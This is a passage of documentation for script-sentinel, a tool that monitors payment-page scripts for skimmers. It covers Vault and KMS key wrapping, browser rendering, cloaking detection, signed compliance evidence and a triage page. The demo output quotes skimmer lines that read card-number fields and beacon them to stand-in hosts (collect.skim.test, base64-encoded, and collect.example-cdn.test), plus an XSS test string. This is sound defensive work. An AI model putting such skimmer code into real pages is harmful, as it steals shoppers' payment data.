$ uv run sentinel webhooks keyring --check; echo "exit $?"
transit key transit/sentinel at http://127.0.0.1:8200, latest version v2
k2026a               seals  vault v1  (re-wrap: sentinel webhooks wrap-keys)
exit 8
$ uv run sentinel webhooks wrap-keys > keys.wrapped
k2026a               vault v1  -> vault v2  rewrapped
1 of 1 keys changed (transit/sentinel at http://127.0.0.1:8200, v2)
$ SENTINEL_VAULT_TOKEN=revoked uv run sentinel worker --once; echo "exit $?"
error: key 'k2026a': Vault refused to decrypt with transit/sentinel at http://127.0.0.1:8200: HTTP 403: permission denied
exit 2
```

- **Wrapping doesn't change the keys,** so the rows sealed with `k2026a` open as before and
  nothing needs `reseal`: `wrap-keys` encrypts each plain entry with the Transit key and
  prints the keyring in the same order (what changed goes to stderr). Replace
  `SENTINEL_WEBHOOK_KEYS` (or its file) with the output and restart. Plain and wrapped
  entries can be mixed while you move over.
- **New keys never need to exist in plain text outside Vault:** `webhooks keygen --wrap
  --key-id k2027a` asks Transit for a data key and gets back only its wrapped form. Put it
  first and run `reseal`, as with any new key.
- **Rotating the Transit key** (`vault write -f transit/keys/sentinel/rotate`) leaves old
  entries readable; `wrap-keys` re-wraps them with the latest version (Vault's `rewrap`, so
  the key isn't sent back), and `keyring --check` exits 8 while any entry is plain or
  behind, for a CI or compliance check. After that, Vault's `min_decryption_version` can
  retire the old version.
- **A refused, unreachable or misconfigured Vault stops startup** (exit 2, with the reason;
  the token is never echoed): a process that can't open the keys doesn't start and then
  fail every delivery. Each unwrap is a Vault request under the token's policy, so it shows
  in Vault's audit log, and revoking the policy stops new processes from getting the keys.
- **The policy** the API and the worker need is `decrypt` on `transit/decrypt/sentinel`.
  The CLI's `wrap-keys` also needs `encrypt`, `rewrap` and `read` on the key, and `keygen
  --wrap` needs `transit/datakey/wrapped/sentinel`; run those with an operator's token.
- **The token** comes from `SENTINEL_VAULT_TOKEN`, from `SENTINEL_VAULT_TOKEN_FILE` (a
  file the Vault agent keeps current, read at startup), or from a login (below).
  `SENTINEL_VAULT_ADDR` must be HTTPS (HTTP only to localhost) and `SENTINEL_VAULT_CA_CERT`
  names a private CA; proxy variables are ignored, so the token goes straight to Vault.

This moves the keys out of the deployment's configuration, not out of the process: a
running API or worker holds them, as it must to sign webhooks, and someone with a token
allowed to `decrypt` with the key plus the wrapped keyring can unwrap it the same way.

##### Log in with AppRole or Kubernetes instead of a token

A static token in the environment is one more long-lived secret to leak. With
`SENTINEL_VAULT_AUTH_METHOD`, each process logs in when it starts and gets a token of its
own: `approle` exchanges a role ID and a secret ID, `kubernetes` the pod's service account
token. That token is revoked (`auth/token/revoke-self`) as soon as the keys are unwrapped,
so it exists for the moment it is needed and a copy taken from the process later is
already dead. Below, the toy engine stands in again, started with an AppRole
(`python examples/vault_transit.py --approle sentinel-api=0c8f2b6e-demo-secret`); it
prints each login and revocation. CI runs the same steps against real Vault.

```console
$ export SENTINEL_VAULT_AUTH_METHOD=approle SENTINEL_VAULT_ROLE_ID=sentinel-api SENTINEL_VAULT_SECRET_ID_FILE=./secret-id
$ uv run sentinel webhooks keyring --check; echo "exit $?"
transit key transit/sentinel at http://127.0.0.1:8200, latest version v1
k2027a               seals  vault v1
exit 0
$ uv run sentinel webhooks list
ops                  enabled  json  >= medium   (all sites)  http://127.0.0.1:9100/hooks
    events: findings.raised, scan.failed, scan.recovered  secret: whsec_jqym…  stored: encrypted (k2027a)
$ uv run sentinel worker --once
$ SENTINEL_VAULT_SECRET_ID_FILE= SENTINEL_VAULT_SECRET_ID=expired uv run sentinel worker --once; echo "exit $?"
error: key 'k2027a': Vault refused the AppRole login at auth/approle: HTTP 400: invalid role or secret ID
exit 2
```

and the engine's side of it:

```console
toy vault: approle login for 'sentinel-api': token hvs.toy-3a94… issued
toy vault: token hvs.toy-3a94… revoked by its holder
toy vault: approle login for 'sentinel-api': token hvs.toy-7162… issued
toy vault: token hvs.toy-7162… revoked by its holder
toy vault: approle login for 'sentinel-api': token hvs.toy-68bf… issued
toy vault: token hvs.toy-68bf… revoked by its holder
```

- **AppRole:** `SENTINEL_VAULT_ROLE_ID` and the secret ID in `SENTINEL_VAULT_SECRET_ID` or
  `SENTINEL_VAULT_SECRET_ID_FILE` (a mounted secret). The role's policy is the one above:
  `decrypt` on the key for the API and the worker.
- **Kubernetes:** `SENTINEL_VAULT_KUBERNETES_ROLE` names the Vault role bound to the pod's
  service account; the token is read from
  `SENTINEL_VAULT_KUBERNETES_TOKEN_FILE` (default
  `/var/run/secrets/kubernetes.io/serviceaccount/token`). A projected token with Vault as
  its audience is better than the default one. Vault checks it with the cluster's
  TokenReview API, so no secret has to be handed to the pod at all.
- **The mount** defaults to `approle` or `kubernetes`; `SENTINEL_VAULT_AUTH_MOUNT` names
  another (`auth/clusters/prod`). The namespace and CA settings apply to the login too.
- **One login per process.** `serve` and `worker` open the keyring once and hand it on, and
  `webhooks keyring` reads the Transit key's version with the same login, so a secret ID
  limited in uses (`secret_id_num_uses`) is spent predictably: one use per start. A
  keyring with no wrapped entries doesn't log in at all.
- **Misconfiguration stops startup** (exit 2): a login method with a token as well, an
  AppRole without a secret ID, a missing or empty token file, a role setting for the other
  method. A refused login names the method and its mount, never the secret.
- **A failed revoke doesn't stop the process:** the keys are already in memory, and the
  token still expires at the end of its TTL, so keep the role's `token_ttl` short (a few
  minutes is plenty).

#### Or keep it wrapped by AWS KMS

On AWS without Vault, `SENTINEL_AWS_KMS_KEY_ID` names a KMS key (an id, an ARN or an
`alias/…`) and entries are `ID=aws-kms:…` instead, the same envelope: the data key
encrypted under a KMS key that never leaves KMS, unwrapped once at startup. The same
commands work (`keygen --wrap`, `wrap-keys`, `keyring --check`). Below, KMS is
[moto](https://github.com/getmoto/moto)'s server on loopback (`moto_server -p 5055`, in the
dev dependencies), so the error texts are moto's; CI runs the same steps against it with
signatures and IAM policies enforced, the API and the worker running as a user that may
only `kms:Decrypt`.

```console
$ export SENTINEL_AWS_KMS_KEY_ID=alias/sentinel SENTINEL_AWS_REGION=eu-west-1 SENTINEL_AWS_KMS_ENDPOINT=http://127.0.0.1:5055
$ uv run sentinel webhooks keyring --check; echo "exit $?"
aws kms key alias/sentinel in eu-west-1 at http://127.0.0.1:5055
k2026a               seals  plaintext  (wrap it: sentinel webhooks wrap-keys)
exit 8
$ uv run sentinel webhooks wrap-keys > keys.wrapped
k2026a               plaintext -> aws kms   wrapped
1 of 1 keys changed (alias/sentinel in eu-west-1 at http://127.0.0.1:5055)
$ cut -c1-44 keys.wrapped
k2026a=aws-kms:MzhhMDRhZGItOGQyNy00ZDkzLTk1M
$ export SENTINEL_WEBHOOK_KEYS="$(cat keys.wrapped)"
$ uv run sentinel webhooks list
ops                  enabled  json  >= medium   (all sites)  http://127.0.0.1:9100/hooks
    events: findings.raised, scan.failed, scan.recovered  secret: whsec_q15s…  stored: encrypted (k2026a)
$ sed 's/^k2026a=/k2026b=/' keys.wrapped > keys.swapped
$ SENTINEL_WEBHOOK_KEYS="$(cat keys.swapped)" uv run sentinel worker --once; echo "exit $?"
error: key 'k2026b': KMS refused to decrypt with alias/sentinel: InvalidCiphertextException (wrapped for another entry id, under another KMS key, or corrupt; to move entries from an old key run `sentinel webhooks wrap-keys --from-key <old key>`)
exit 2
```

Moving to another KMS key (a new key in another account, say, or an alias pointed at a new
key) is explicit. Under the new key the old entries don't open, and `wrap-keys --from-key`
re-encrypts them (KMS's `ReEncrypt`, so the key isn't returned):

```console
$ export SENTINEL_AWS_KMS_KEY_ID=alias/sentinel-2027
$ uv run sentinel webhooks keyring; echo "exit $?"
error: key 'k2026a': KMS refused to decrypt with alias/sentinel-2027: AccessDeniedException: The ciphertext refers to a customer master key that does not exist, does not exist in this region, or you are not allowed to access. (wrapped for another entry id, under another KMS key, or corrupt; to move entries from an old key run `sentinel webhooks wrap-keys --from-key <old key>`)
exit 2
$ uv run sentinel webhooks wrap-keys --from-key alias/sentinel > keys.wrapped
k2026a               aws kms   -> aws kms   rewrapped
1 of 1 keys changed (alias/sentinel-2027 in eu-west-1 at http://127.0.0.1:5055)
$ export SENTINEL_WEBHOOK_KEYS="$(cat keys.wrapped)"
$ uv run sentinel webhooks keyring --check; echo "exit $?"
aws kms key alias/sentinel-2027 in eu-west-1 at http://127.0.0.1:5055
k2026a               seals  aws kms
exit 0
```

- **Each entry is bound to its id.** Every wrap carries the encryption context
  `{"service": "script-sentinel", "keyring_entry": "<id>"}`, so KMS opens a value only
  under the id it was made for: entries swapped or pasted under another id stop startup
  (above) instead of sealing with the wrong key. The context is in CloudTrail too, so each
  `Decrypt` there says which entry it was for, and a key policy can require it
  (`kms:EncryptionContext:service`).
- **Each unwrap is pinned to the configured key** (`Decrypt` names `KeyId`), so an entry
  under any other key is refused, even one the process's role could use. KMS's automatic
  key rotation keeps the key id and needs nothing from here; only moving to a *different*
  key needs `--from-key` (repeatable), which only `wrap-keys` accepts.
- **Credentials are AWS's usual chain,** so there is no secret setting of its own: the
  `AWS_*` environment variables, a profile, web identity (EKS IAM roles for service
  accounts), the container endpoint (ECS task roles, EKS Pod Identity) or the instance
  role. The region comes from `SENTINEL_AWS_REGION`, a key ARN, `AWS_REGION` or the
  profile. `SENTINEL_AWS_KMS_ENDPOINT` points at a VPC endpoint (HTTPS, HTTP only to
  localhost); `AWS_CA_BUNDLE` names a private CA.
- **The policy** the API and the worker need is `kms:Decrypt` on the key. `wrap-keys`
  also needs `kms:Encrypt`, plus `kms:ReEncryptFrom` on the old key and `kms:ReEncryptTo`
  on the new one when moving; `keygen --wrap` needs `kms:GenerateDataKeyWithoutPlaintext`.
- **One key service at a time.** Setting both `SENTINEL_VAULT_ADDR` and
  `SENTINEL_AWS_KMS_KEY_ID` stops startup, and a `vault:` entry under AWS KMS (or the
  other way round) is named and refused. botocore is the optional `aws` extra
  (`pip install 'script-sentinel[aws]'`); the image includes it.

### Render pages to see what loads at runtime

Static parsing sees the HTML as served. The fixture shop's support page has three scripts
there; its chat widget, which a tag-manager style snippet injects, isn't one of them. Turn
rendering on for the site and choose a renderer (`pip install 'script-sentinel[render]'`
and `playwright install chromium`, or point `SENTINEL_RENDER_BROWSER_PATH` at a Chromium):

```console
$ uv run sentinel sites update help --render
updated site help: scan every 168h, robots.txt respected, pages rendered
$ SENTINEL_RENDERER=playwright uv run sentinel scan run help
scan 68ed745d-d799-49b7-bd9c-fa003eabccfe of help: completed in 1.39s (1 pages: 1 ok)
  ok       http://127.0.0.1:8000/support.html  200  7 scripts (4 new)
      headers: nosniff, Referrer-Policy
      rendered in 1315 ms: 4 scripts only the running page had
        http://127.0.0.1:8000/js/app.js  (classic, pending)  sha384-oaeGFW/oKjuWczG…
        http://127.0.0.1:8000/support.html#inline-1  (classic, pending)  sha384-GtFROaISzR2ssk/…
        http://127.0.0.1:8000/js/support.mjs  (module, pending)  sha384-K1d8rIy0J+X73i/…
      + http://127.0.0.1:8001/widgets/v1/loader.js  (classic, injected, pending)  sha384-Aah8HL4KvqZS0Me…
          loaded by http://127.0.0.1:8000/support.html
      + http://127.0.0.1:8001/widgets/v1/chat-ui.js  (classic, injected, pending)  sha384-AFB8O5Oy4NEijrA…
          loaded by http://127.0.0.1:8001/widgets/v1/loader.js
      + http://127.0.0.1:8000/support.html#inline-2  (classic, injected, pending)  sha384-2e2VIw8CepL/Tp7…
      + http://127.0.0.1:8000/js/hours.mjs  (module, imported, pending)  sha384-syUVRaROBmPY4Qy…
          loaded by http://127.0.0.1:8000/js/support.mjs
inventory: 7 scripts seen, 4 new
authorization: 0 approved, 7 pending, 0 rejected
bodies: 5 external fetched, 0 failed; 4 new versions, 0 scripts changed
```

The page's first render is a baseline, so these four are inventoried, not reported. From
then on they are watched like any other script. Here the chat UI, which no HTML anywhere
references, is compromised on the CDN:

```console
$ SENTINEL_RENDERER=playwright uv run sentinel scan run help --fail-on high
…
      ~ http://127.0.0.1:8001/widgets/v1/chat-ui.js  (classic, injected, pending)  sha384-eotX9EDtrC54iHj…
          loaded by http://127.0.0.1:8001/widgets/v1/loader.js
…
findings: 1 (review with: sentinel findings show ID)
  HIGH     401aee16-d851-48a1-ab41-5445f51cf182  Script changed: http://127.0.0.1:8001/widgets/v1/chat-ui.js
           the code changed; references new hosts: collect.skim.test; reads cookie and sends data to collect.skim.test
$ echo $?
5
$ uv run sentinel findings show 401aee16-d851-48a1-ab41-5445f51cf182 | head -5
finding 401aee16-d851-48a1-ab41-5445f51cf182 (help): script.changed, open
  HIGH     Script changed: http://127.0.0.1:8001/widgets/v1/chat-ui.js
           the code changed; references new hosts: collect.skim.test; reads cookie and sends data to collect.skim.test
  pages: http://127.0.0.1:8000/support.html
  found by rendering the page; loaded by: http://127.0.0.1:8001/widgets/v1/loader.js
```

How it works:

- The browser loads the URL the static fetch ended up at, in a fresh context (no cookies or
  storage carried between pages), waits for the load event and then up to
  `SENTINEL_RENDER_SETTLE_SECONDS` for the network to go quiet, so loaders get to load.
- A `MutationObserver` installed before any page script, in an isolated world the page
  can't see or tamper with, keeps every `<script>` element that enters the document with
  the attributes it had on insertion. Network events add scripts with no element (module
  imports, `import()`), and their initiators say which script loaded what.
- A script whose element is gone again when rendering ends is marked `REMOVED ITS
  ELEMENT`, a common way for loaders to hide from DOM checks.
- Only the main frame counts (an iframe is another document). Images, media and fonts are
  never downloaded, service workers are blocked, a script's navigation off the allowlist is
  answered with an empty `204` so the browser stays put, and a page that redirects off the
  allowlist fails to render.
- With `SENTINEL_BLOCK_PRIVATE_ADDRESSES` on, the browser makes no HTTP connections itself.
  Every request it makes (the page, scripts, `fetch()`, iframes, workers' requests) is
  intercepted and made by the renderer, which follows redirects itself (up to
  `SENTINEL_MAX_REDIRECTS`, each body capped at `SENTINEL_MAX_SCRIPT_BYTES`) and hands the
  final answer back. Hops on the site's own origins go straight out; every other hop goes
  through the guard, so a script, iframe or redirect aimed at `169.254.169.254` or an
  internal host is aborted, and the snapshot warns: `the address guard refused 1
  request(s) the rendered page made to non-public addresses: http://127.0.0.1:8001/...`.
  Cookies and `Authorization` stay with the first origin when a redirect crosses to
  another. WebSockets to other origins are closed, since the guard can't carry them. The
  redirects have to be followed by the renderer because Playwright doesn't route a
  redirect's next hop: the browser would connect to it directly. One side effect: the
  browser sees a redirected script's body under its first URL, so that URL is the one
  inventoried (the scanner's own download follows the redirect, as before).
- Rendering never fails a scan: a page that can't be rendered keeps its static inventory
  and its snapshot says why (`failed`, or `unavailable` when `SENTINEL_RENDERER` is off).

#### Catch a script that cloaks

A skimmer that cloaks serves its payload only to what looks like a shopper's browser and
clean code to everything else, scanners included, so hashing what the scanner downloads
can't see it. With rendering on, the browser keeps the body of every script it received,
and each scan compares them with the scanner's own downloads. The fixture CDN can
simulate it: a `NAME.browser.js` next to `NAME.js` is served instead of it, to browsers
only. Until then, every scan of the support page ends with `browser vs fetcher: 5 match`.
Then the chat UI starts cloaking (the file is the chat UI plus a card skimmer):

```console
$ cat > examples/fixture-cdn/widgets/v1/chat-ui.browser.js
$ SENTINEL_RENDERER=playwright uv run sentinel scan run help
…
inventory: 7 scripts seen, 0 new
authorization: 0 approved, 7 pending, 0 rejected
bodies: 5 external fetched, 0 failed; 1 new versions, 0 scripts changed
browser vs fetcher: 4 match, 1 differs
warning: 1 scripts served the rendering browser a different body than a direct download, which got the same body twice (possible cloaking); see: sentinel findings list help
findings: 1 (review with: sentinel findings show ID)
  HIGH     698dcc8b-5250-4664-a644-81be3b25a65c  Script served the browser a different body: http://127.0.0.1:8001/widgets/v1/chat-ui.js
           the browser received a different body than a direct download, which got the same body twice; the browser's body references hosts the direct download doesn't: collect.skim.test; sends data to a host it hides: collect.skim.test; reads payment card fields (cardnumber) and sends data to collect.skim.test; watches form input (change) and sends data to collect.skim.test; is obfuscated: sensitive text hidden by encoding
$ uv run sentinel findings show 698dcc8b-5250-4664-a644-81be3b25a65c | sed -n 4,14p
  pages: http://127.0.0.1:8000/support.html
  found by rendering the page; loaded by: http://127.0.0.1:8001/widgets/v1/loader.js
  http://127.0.0.1:8001/widgets/v1/chat-ui.js: a direct download got sha384 00507c3b93b2e0d1… twice; the browser got 297dac844ad0d33f… (the diff below goes from one to the other)
  size: 233 -> 424 bytes (+191)   entropy: 4.93 -> 5.13 bits/char (+0.19)
  tokens: -0 +45 of 50 -> 95 (similarity 69%)
  new hosts: collect.skim.test
@@ line 6 -> line 6 @@
  … settings . greeting || "Chat with us" ;
+ d . addEventListener ( "change" , function ( ) {
+ var c = d . querySelector ( "#cardnumber" ) ;
+ if ( c ) navigator . sendBeacon ( "https://" + atob ( "Y29sbGVjdC5za2ltLnRlc3Q=" ) + "/c" , c . value ) ;
```

The scanner's view of the chat UI didn't change (`0 scripts changed`), so without the
comparison this scan would have been quiet. How it decides:

- Each body the browser received (main frame, `2xx`, decoded) is kept under the URL the
  page asked for, up to `SENTINEL_MAX_SCRIPT_BYTES` each and 32 MiB per page; what doesn't
  fit is skipped. Its SHA-384 is compared with the fetcher's body for the same URL.
- The same bytes: `match`. Different bytes: the scanner downloads the script once more.
  If it gets its first body again, the script answers the scanner consistently and the
  browser differently: `differs`. If the second download differs too, the script changes
  on every request (a timestamp or a nonce in it) and the comparison says nothing:
  `volatile`. If the second download fails, or the scanner never got a body: `unchecked`.
  Every script fetch records the outcome and the browser's hash (`render_check` and
  `rendered_sha384` in `scan show --json` and the API).
- A body that `differs` is recorded as a version the script serves (so a pinned approval
  goes back to `pending`), and raises `script.cloaked` instead of `script.changed`: the
  diff from the scanner's body to the browser's, the heuristics' verdicts on what the
  browser got, `medium` to start with, `high` when only the browser's body references new
  hosts, `low` when only comments or whitespace differ, and one step up on a payment page.
  It is reported even on a page's first scan, and not again while a finding for the same
  body is open or acknowledged; a resolved one comes back if the script keeps cloaking.
- A vendor that serves different builds on purpose (by user agent, say) is accepted by
  approving the script: a pinned approval covers the bodies it serves now, the browser's
  included, and an approved body raises nothing.
- The scanner downloads scripts after the browser has rendered the pages, so a release
  that lands in between can look like a difference once; the next scan settles it.

### Export evidence for an assessment

`sentinel evidence export` gathers what a PCI DSS 6.4.3 / 11.6.1 assessment asks about a
site over a period (90 days unless `--since`, `--until` or `--days` say otherwise): how
often each payment page was checked and the longest gap, the inventory with
justifications and hashes, findings and how they were handled, alerts, and the audit
trail's head. Here it runs against the demo after the analytics tag was compromised (the
finding is still open, the tag is back in review and the import map was never approved):

```console
$ uv run sentinel evidence export demo -o evidence-demo.json
wrote json evidence for demo (2026-09-03 to 2026-12-02) to evidence-demo.json: 7 pass, 1 warn, 2 fail; digest e73e1355ec9f130c81463c663f2bf3b104bf7dd4266712cfa57d60af95c088fa
$ uv run sentinel evidence export demo --format markdown
# Script integrity evidence: demo

- **Period:** 2026-09-03 10:12 to 2026-12-02 10:12 UTC (90 days)
- **Generated:** 2026-12-02 10:12 UTC by script-sentinel 0.1.0
- **Origins:** http://127.0.0.1:8000; scanned every 168h
- **Checks:** 7 pass, 1 warn, 2 fail
- **Audit trail head at the end of the period:** #15 `3fb86155bdb0912384d2d3a4dcc835f8e98b1e931c162ccf087228cc2bfa89d6`
- **Document digest (SHA-256):** `85c094e594d7a1658071664a4b12ab5a5824f2d1988426d13d39412ae995c81c`
- **Signature:** not signed

> The checks point at gaps in what script-sentinel recorded for PCI DSS 6.4.3 and 11.6.1; they are not a compliance determination.

## Checks

| Result | Req. | Check | Detail |
|---|---|---|---|
| PASS | 6.4.3 | Payment pages are registered for monitoring | 1 payment page(s) monitored |
| PASS | 11.6.1 | Each payment page was checked at least once every 7 days | no gap longer than 7 days between successful inventories |
| PASS | 11.6.1 | Payment page checks succeeded | no failed check of a payment page in the period |
| **FAIL** | 6.4.3 | Every payment page script was authorized | 2 script(s) not approved |
| PASS | 6.4.3 | Every approved payment page script has a written justification | each approved script has a justification (its own, or its policy's) |
| PASS | 6.4.3 | The integrity of each payment page script is checked | every script's body was hashed (SHA-384) at its last inventory |
| PASS | 11.6.1 | Security-impacting headers of payment pages are captured and compared | headers captured on every inventory; 0 change(s) recorded |
| **FAIL** | 11.6.1 | Detected changes were responded to | 1 high or critical finding(s) unresolved |
| WARN | 11.6.1 | Changes raise alerts to people | no enabled webhook receives findings.raised for this site |
| PASS | general | The authorization audit trail is intact | 15 event(s) verified; head 3fb86155bdb0912384d2d3a4dcc835f8e98b1e931c162ccf087228cc2bfa89d6 |

**Every payment page script was authorized** (fail):

- http://127.0.0.1:8000/checkout.html#inline-2: pending on http://127.0.0.1:8000/checkout.html
- http://127.0.0.1:8001/analytics/v2/tag.js: pending on http://127.0.0.1:8000/checkout.html, http://127.0.0.1:8000/index.html
…
```

The report goes on with the pages (inventories, failures, longest gap, headers and their
changes), the inventory (status then and now, justification and where it came from, who
decided, SRI value, `integrity` result), scans, findings with who handled them and their
notes, alerts and the audit events of the period. `--fail-on-gaps` exits 7 when a check
fails, so a monthly job can gate on it. The JSON is the document of record; keep it
somewhere the database's administrators can't write, and check it later:

```console
$ uv run sentinel evidence verify evidence-demo.json --against-db
evidence-demo.json: digest verified, not signed and the database still holds its audit head (demo, 7 pass, 1 warn, 2 fail)
$ jq '.checks[3].status = "pass"' evidence-demo.json > edited.json
$ uv run sentinel evidence verify edited.json
edited.json: the digest doesn't match the contents: the document was changed after export
$ psql -c "update authorization_events set reason='approved in error' where seq=11"
$ uv run sentinel evidence verify evidence-demo.json --against-db
evidence-demo.json: the audit trail breaks at event 11: the event's contents do not match its hash
```

A trail rebuilt from scratch with fresh hashes verifies on its own, but not against an
export made before: event #15 no longer has the hash the export recorded. `sentinel
evidence render FILE` prints the Markdown report of a saved export after checking its
digest (and signature, if it has one).

#### Sign exports

The digest and the audit head catch an edited file or a rebuilt trail, but not someone who
can rewrite the database *and* every stored export: they rebuild the trail, export again
and the new digest matches. A signature from a key they don't hold closes that gap.
`sentinel evidence keygen` writes an Ed25519 key pair (the private key with mode 0600,
encrypted when `SENTINEL_EVIDENCE_SIGNING_KEY_PASSPHRASE` is set; an
`openssl genpkey -algorithm ed25519` key works too). Whoever runs exports keeps the private
key; the assessor keeps the `.pub` file. Against the demo, after the vendor tag was
compromised:

```console
$ uv run sentinel evidence keygen signing.key
wrote signing.key (private) and signing.key.pub (public); key id 36f1bceb1a0038c01fa6b00673b5993f
$ uv run sentinel evidence export demo --signing-key signing.key -o evidence.json
wrote json evidence for demo (2026-09-10 to 2026-12-09) to evidence.json: 7 pass, 1 warn, 2 fail; digest 5d8ff4069493b039390fc3d1a29b2de48ede268d0a2548935877f7af5798300f; signed by key 36f1bceb1a0038c01fa6b00673b5993f
$ uv run sentinel evidence verify evidence.json --public-key signing.key.pub --against-db
evidence.json: digest verified, signed by trusted key 36f1bceb1a0038c01fa6b00673b5993f and the database still holds its audit head (demo, 7 pass, 1 warn, 2 fail)
```

Now forge a clean report: mark every check as passed, recompute the digest, and either
re-sign it with another key (`forged.json`) or drop the signature (`stripped.json`). Both
pass a check that doesn't name a key, which is why the assessor's check must:

```console
$ uv run sentinel evidence verify forged.json
forged.json: digest verified, signature by key f7d35288d1a63e18fc87c67ba890a7bf intact (give --public-key to check who signed) (demo, 10 pass, 0 warn, 0 fail)
$ uv run sentinel evidence verify forged.json --public-key signing.key.pub
forged.json: signed by key f7d35288d1a63e18fc87c67ba890a7bf, which is not a trusted key (36f1bceb1a0038c01fa6b00673b5993f)
$ uv run sentinel evidence verify stripped.json --public-key signing.key.pub
stripped.json: the document is not signed, and a trusted public key was given
```

The signature covers the document's canonical JSON (sorted keys, no whitespace) with
everything but the `signature` member, so the digest is signed too, and it records the
algorithm, the public key and its id (32 hex digits of the key's SHA-256). Signing doesn't
change the digest: the same export signed or unsigned has the same one. With
`SENTINEL_EVIDENCE_SIGNING_KEY_FILE` set, the CLI and `GET /v1/sites/{name}/evidence` sign
every export (the Markdown report names the key), and the API refuses to start if the key
can't be loaded. `--public-key` can be repeated, so exports signed before a key rotation
still verify; `sentinel evidence public-key [KEYFILE]` prints a key's public half.

### Explain a finding

A finding carries everything the rules measured; `findings explain` turns it into a few
sentences for whoever has to act on it. The built-in explainer is deterministic and needs
no network:

```console
$ uv run sentinel findings explain 524abe8b-03e4-49eb-8d62-c0497792ee65
finding 524abe8b-03e4-49eb-8d62-c0497792ee65 (demo): script.changed, open
  CRITICAL Script changed: http://127.0.0.1:8001/analytics/v2/tag.js
           the code changed; references new hosts: collect.example-cdn.test; reads payment card fields (cardnumber) and sends data to collect.example-cdn.test; watches form input (change) and sends data to collect.example-cdn.test; runs on a payment page
  explained by builtin (stored 2026-12-02 10:02:51Z); advisory, the severity is the rules'

  http://127.0.0.1:8001/analytics/v2/tag.js changed on a payment page. The new code reads payment card fields (cardnumber) and sends data to collect.example-cdn.test.
  - HIGH: Reads payment card fields (cardnumber) and sends data to collect.example-cdn.test.
  - HIGH: Watches form input (change) and sends data to collect.example-cdn.test.
  - New hosts referenced: collect.example-cdn.test.
  - Size went from 209 to 378 bytes (+169).
  - Added near line 6: document.addEventListener("change", function(e) { if(e.target.name === "cardnumber") navigator.sendBeacon("https://collect.example-cdn.test/c", e.target.value)…
  Next: Treat this as a possible skimmer until shown otherwise. Compare the code with the vendor's published release or ask the vendor; if the change can't be explained, remove or block the script from the payment pages (reject it, or pin the last good version with SRI) and start incident response. Resolve the finding with a note saying what you found.
```

To have a model write it instead, point the explainer at any OpenAI-compatible chat
endpoint; a local one keeps the code on your network:

```bash
export SENTINEL_EXPLAINER=llm
export SENTINEL_LLM_BASE_URL=http://localhost:11434/v1   # Ollama; or vLLM, llama.cpp, a hosted API
export SENTINEL_LLM_MODEL=qwen2.5-coder:7b
# export SENTINEL_LLM_API_KEY=...                         # if the endpoint needs one
uv run sentinel findings explain 524abe8b-03e4-49eb-8d62-c0497792ee65 --refresh
```

Explanations are stored per finding and explainer (`--refresh` asks again), shown by
`findings show`, and included in evidence exports. If the model can't be reached or
answers with anything but the expected JSON, the built-in explanation is printed with a
note saying why, and nothing is stored. The tests use a stand-in endpoint; no model was
run for this README.

### Triage in a browser

The people who approve scripts and work findings are often not the ones who use a
terminal. `/triage` is a page on the API for them: three static files, no build step and
nothing the API doesn't do. It signs in with an API key, or as a person through your
identity provider (see [Signing in on the page](#signing-in-on-the-page)), and each request
it makes is authorized like any other client's. It asks `GET /v1/whoami` what the caller
holds, shows who is signed in and offers only what their role allows: a `reader` sees
everything but no Approve button, an `operator` works findings but can't approve scripts.
The API still checks every change. The audit trail records the key's or the person's name,
as it would from the CLI.

![The triage page: a critical finding with its severity reasons, skimmer verdicts and the
token diff](docs/images/triage-findings.png)

A real run of the demo from [See it work](#see-it-work) (SQLite, the fixture shop, the
compromised analytics tag, an `admin` key from `sentinel keys create`), opened in
Chromium. The page has four tabs:

- **Approvals:** the scripts waiting for a decision. Each shows its hashes, why it is
  pending (`the body changed since prefix policy … pinned it`), what the skimmer
  heuristics make of its current body, and its unresolved findings. Approving needs a
  justification and a scope; rejecting needs a reason.
- **Findings:** open and acknowledged findings, worst first, filterable by status and
  severity. A finding shows why it got its severity, the verdicts, new hosts and URLs, and
  the token diff; it can be acknowledged, resolved (a note is required), reopened or
  explained. The address names the selected finding (`/triage#/demo/findings/ID`), so it
  can be linked from a ticket.
- **Inventory:** every script with its status, justification or reason, who decided and
  its SRI value.
- **Evidence:** the report for the last N days with its checks, digest, signature and
  audit-trail state. *Download JSON* saves the bytes the API served, so the file passes
  `sentinel evidence verify`.

What it does about the data it shows: a changed script is an attacker's code, and a
locator is a URL they chose. The page builds every element from text nodes, never from
HTML, and shows locators as text rather than links. Its content security policy allows
scripts, styles and requests from its own origin only and turns on trusted types, so an
HTML string can't reach the DOM even by mistake; a browser test puts
`</pre><img src=x onerror=…>` into a skimmer and checks it shows up as characters.

Limits: the key is kept in memory, or in the tab's `sessionStorage` if *Keep for this tab*
is ticked, and anything that runs on the API's origin could read it there; serve the API
on its own origin. `SENTINEL_TRIAGE_UI_ENABLED=false` turns the page off; nothing else
changes.

#### Signing in on the page

With an issuer configured for the API (see
[Let people sign in with your identity provider](#let-people-sign-in-with-your-identity-provider))
and a client registered for the page, people sign in on the page itself instead of pasting
a token:

```console
$ export SENTINEL_OIDC_ISSUER=http://127.0.0.1:9400 SENTINEL_OIDC_AUDIENCE=script-sentinel,triage
$ export SENTINEL_OIDC_ROLE_MAP='admin=sec-admins; reader=engineering; operator@demo=shop-team'
$ export SENTINEL_TRIAGE_OIDC_CLIENT_ID=triage
$ uv run sentinel serve --port 8080 &
$ curl -s localhost:8080/triage/config | jq .
{
  "sign_in": {
    "provider": "127.0.0.1",
    "authorization_endpoint": "http://127.0.0.1:9400/authorize",
    "client_id": "triage",
    "scope": "openid email profile",
    "redirect_uri": "http://localhost:8080/triage",
    "nonce": true
  }
}
```

The page then shows *Sign in with 127.0.0.1*. It is the authorization code flow with PKCE:

1. The page makes a PKCE verifier, a `state` and a `nonce`, keeps them in the tab's
   `sessionStorage` and sends the browser to the provider's authorization endpoint.
2. The provider sends the browser back to `/triage?code=…&state=…`. The page checks the
   `state` against the one it kept and takes the code out of the address and the history
   straight away.
3. It posts the code and the verifier to `POST /triage/token`. The service exchanges them
   at the provider's token endpoint and checks the token with the same verifier the API
   uses. The ID token must also carry the tab's nonce. Only then is the token handed back.
4. The page uses that token as its bearer, as if it had been pasted, and signs out by
   itself when it expires.

The exchange runs on the service, not in the browser, for three reasons. The page's CSP
keeps `connect-src 'self'`, so the provider's token endpoint doesn't need CORS. A
confidential client's secret (`SENTINEL_TRIAGE_OIDC_CLIENT_SECRET`, sent with HTTP Basic)
never reaches the browser. And a wrong audience, a role map that gives the person nothing,
or a token minted for another tab is reported at sign-in, not as a `401` on the first
click. The refresh token never reaches the browser: without sessions (below) it is
dropped, and no cookie is set.

A real run with the toy issuer (its `/authorize` asks who to be instead of a password) and
